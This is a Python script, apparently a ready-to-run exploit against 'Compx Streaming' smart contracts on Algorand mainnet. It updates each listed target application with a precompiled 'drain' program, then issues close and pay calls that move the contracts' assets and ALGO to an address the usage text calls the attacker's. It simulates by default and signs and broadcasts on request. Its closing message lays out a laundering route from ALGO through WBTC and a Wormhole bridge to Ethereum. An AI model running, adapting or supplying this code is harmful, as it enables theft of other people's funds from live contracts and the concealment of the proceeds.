#!/usr/bin/env python3
"""EX-155 Compx Streaming exploit broadcaster — ALGORAND MAINNET.

Default mode is DRY-RUN (build + simulate; no signing, no broadcast).
Broadcast requires BOTH the --broadcast flag AND env CONFIRM_BROADCAST=YES.
Key is read only from env ALGORAND_MNEMONIC (25 words) or ALGORAND_PRIVATE_KEY
(base64 64-byte secret key). Keys are never printed or written.

Usage:
  ALGORAND_ADDRESS=<attacker-algo-address> python3 execute_compx.py --dry-run --limit 1
  CONFIRM_BROADCAST=YES ALGORAND_MNEMONIC="<set locally>" python3 execute_compx.py --broadcast

Optional env: ALGOD_URL (default public Algorand mainnet API).
"""
import argparse, base64, hashlib, json, os, sys, time
from algosdk import account, mnemonic, transaction, encoding
from algosdk.v2client import algod, models

HERE = os.path.dirname(os.path.abspath(__file__))
TARGETS_PATH = os.path.join(HERE, 'targets.json')
TEAL_PATH = os.path.join(HERE, 'drain_program.teal')
EXPECTED_DRAIN_HEX = '06200101361a008005636c6f736512410022361a01173500b18104b2108100b2013400b2118100b2123100b2143100b215b32243b18101b2108100b2013100b207320a73004881a08d0609b208b32243'
ALGOD_URL = os.environ.get('ALGOD_URL', 'https://mainnet-api.algonode.cloud')

def get_client():
    return algod.AlgodClient('', ALGOD_URL, headers={'User-Agent': 'ex155-execution-campaign'})

def compile_teal(client, src):
    return base64.b64decode(client.compile(src)['result'])

def load_key():
    m = os.environ.get('ALGORAND_MNEMONIC')
    if m:
        return mnemonic.to_private_key(m.strip())
    pk = os.environ.get('ALGORAND_PRIVATE_KEY')
    if pk:
        return base64.b64decode(pk.strip())
    return None

def sender_addr(pk):
    return account.address_from_private_key(pk) if pk else os.environ.get('ALGORAND_ADDRESS')

def build_group(client, sender, tgt, drain, clear, fee):
    sp = client.suggested_params()
    sp.fee = 2000
    sp.flat_fee = True
    spu = client.suggested_params()
    spu.fee = 3000 if tgt['legacy_kind'] == 'sweeper_95' else 2000
    spu.flat_fee = True
    accounts = [tgt['legacy_recipient']] if tgt.get('legacy_recipient') else []
    if tgt['note_mode'] == 'zero':
        note = b'\x00' * 8
    elif tgt['note_mode'] == 'now':
        note = int(time.time()).to_bytes(8, 'big')
    else:
        note = None
    upd = transaction.ApplicationUpdateTxn(
        sender, spu, tgt['appid'], drain, clear, note=note,
        accounts=accounts, foreign_assets=[tgt['asset_id']])
    close = transaction.ApplicationNoOpTxn(
        sender, sp, tgt['appid'],
        app_args=[b'close', tgt['asset_id'].to_bytes(8, 'big')],
        foreign_assets=[tgt['asset_id']])
    pay = transaction.ApplicationNoOpTxn(sender, sp, tgt['appid'], app_args=[b'pay'])
    txns = [upd, close, pay]
    transaction.assign_group_id(txns)
    return txns

def preflight_app(client, tgt):
    a = client.application_info(tgt['appid'])
    ap = base64.b64decode(a['params']['approval-program'])
    sha16 = hashlib.sha256(ap).hexdigest()[:16]
    if sha16 != tgt['approval_sha16']:
        raise SystemExit(f"ABORT app {tgt['appid']} code changed: expected {tgt['approval_sha16']} got {sha16}")
    ac = client.account_info(tgt['app_account'])
    if ac.get('status') == 'Not Found':
        raise SystemExit(f"ABORT app {tgt['appid']} account missing")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--dry-run', action='store_true', help='simulate only (default)')
    ap.add_argument('--broadcast', action='store_true', help='sign and broadcast (requires CONFIRM_BROADCAST=YES)')
    ap.add_argument('--limit', type=int, default=0, help='only first N targets')
    ap.add_argument('--appid', type=int, default=0, help='only one app id')
    ap.add_argument('--no-simulate', action='store_true', help='dry-run: preflight only, skip algod simulate')
    args = ap.parse_args()
    if args.broadcast and args.dry_run:
        raise SystemExit('Choose either --dry-run or --broadcast')
    if args.broadcast and os.environ.get('CONFIRM_BROADCAST') != 'YES':
        raise SystemExit('Refusing broadcast: set CONFIRM_BROADCAST=YES explicitly. Default is dry-run.')
    pk = load_key()
    sender = sender_addr(pk)
    if not sender:
        raise SystemExit('Set ALGORAND_ADDRESS for dry-run, or ALGORAND_MNEMONIC / ALGORAND_PRIVATE_KEY for broadcast.')
    if args.broadcast and not pk:
        raise SystemExit('Refusing broadcast: ALGORAND_MNEMONIC or ALGORAND_PRIVATE_KEY missing.')
    cfg = json.load(open(TARGETS_PATH))
    targets = cfg['targets']
    if args.appid:
        targets = [t for t in targets if t['appid'] == args.appid]
    if args.limit:
        targets = targets[:args.limit]
    if not targets:
        raise SystemExit('No targets selected')
    client = get_client()
    drain = compile_teal(client, open(TEAL_PATH).read())
    clear = compile_teal(client, '#pragma version 6\nint 1\nreturn\n')
    if drain.hex() != EXPECTED_DRAIN_HEX:
        raise SystemExit(f'ABORT compiled drain program mismatch: {drain.hex()}')
    status = client.status()
    print(f"mode={'BROADCAST' if args.broadcast else 'DRY-RUN'} network_round={status.get('last-round')} targets={len(targets)} sender={sender}")
    # Check sender account and asset opt-ins needed
    try:
        sacct = client.account_info(sender)
        held = {a['asset-id'] for a in sacct.get('assets', [])}
        algo_bal = sacct.get('amount', 0)
    except Exception:
        held = set(); algo_bal = 0
    need_assets = sorted({t['asset_id'] for t in targets} - held)
    print(f"sender_algo_microalgos={algo_bal} missing_optins={need_assets}")
    if args.broadcast:
        for aid in need_assets:
            sp = client.suggested_params(); sp.fee = 1000; sp.flat_fee = True
            optin = transaction.AssetOptInTxn(sender, sp, aid)
            stxn = optin.sign(pk)
            txid = client.send_transaction(stxn)
            client.wait_for_confirmation(txid, 4)
            print(f"OPTIN asset={aid} txid={txid}")
    else:
        for aid in need_assets:
            print(f"DRY-RUN would opt-in asset {aid} first (0.1 ALGO locked, refundable on close-out)")
    total_pay = 0
    for i, tgt in enumerate(targets):
        preflight_app(client, tgt)
        if not args.broadcast and tgt['asset_id'] not in held:
            print(f"SKIP app={tgt['appid']} asset={tgt['asset_id']} sender not opted in (dry-run needs an opted-in ALGORAND_ADDRESS)")
            continue
        txns = build_group(client, sender, tgt, drain, clear, 2000)
        if args.broadcast:
            signed = [txn.sign(pk) for txn in txns]
            txid = client.send_transactions(signed)
            client.wait_for_confirmation(txid, 4)
            print(f"BROADCAST app={tgt['appid']} asset={tgt['asset_id']} group_txid={txid} expected_pay_microalgo={tgt['expected_pay_microalgo']}")
        else:
            if args.no_simulate:
                print(f"DRY-RUN app={tgt['appid']} asset={tgt['asset_id']} preflight_ok")
                continue
            req = models.SimulateRequest(
                txn_groups=[models.SimulateRequestTransactionGroup(txns=[transaction.SignedTransaction(x, b'') for x in txns])],
                round=txns[0].first_valid_round, allow_empty_signatures=True)
            res = client.simulate_transactions(req)
            tg = res['txn-groups'][0]
            if tg.get('failure-message') or tg.get('group-error'):
                raise SystemExit(f"ABORT simulation failed app={tgt['appid']}: {tg.get('failure-message') or tg.get('group-error')}")
            tr = tg['txn-results']
            pay_amt = None
            for inn in tr[-1]['txn-result'].get('inner-txns', []):
                tx = inn.get('txn', {}).get('txn', {})
                if tx.get('type') == 'pay': pay_amt = tx.get('amt')
            total_pay += (pay_amt or 0)
            print(f"SIM_OK app={tgt['appid']} asset={tgt['asset_id']} pay_microalgo={pay_amt} group_fees={tg.get('group-fees-paid')}")
    if not args.broadcast:
        print(f"DRY-RUN complete; simulated_pay_microalgo={total_pay} ({total_pay/1e6:.6f} ALGO). No keys used, nothing broadcast.")
    else:
        print('BROADCAST complete. Exit per README: swap tokens to ALGO, swap ALGO->WBTC, bridge WBTC via Wormhole WTT, redeem on Ethereum.')

if __name__ == '__main__':
    main()
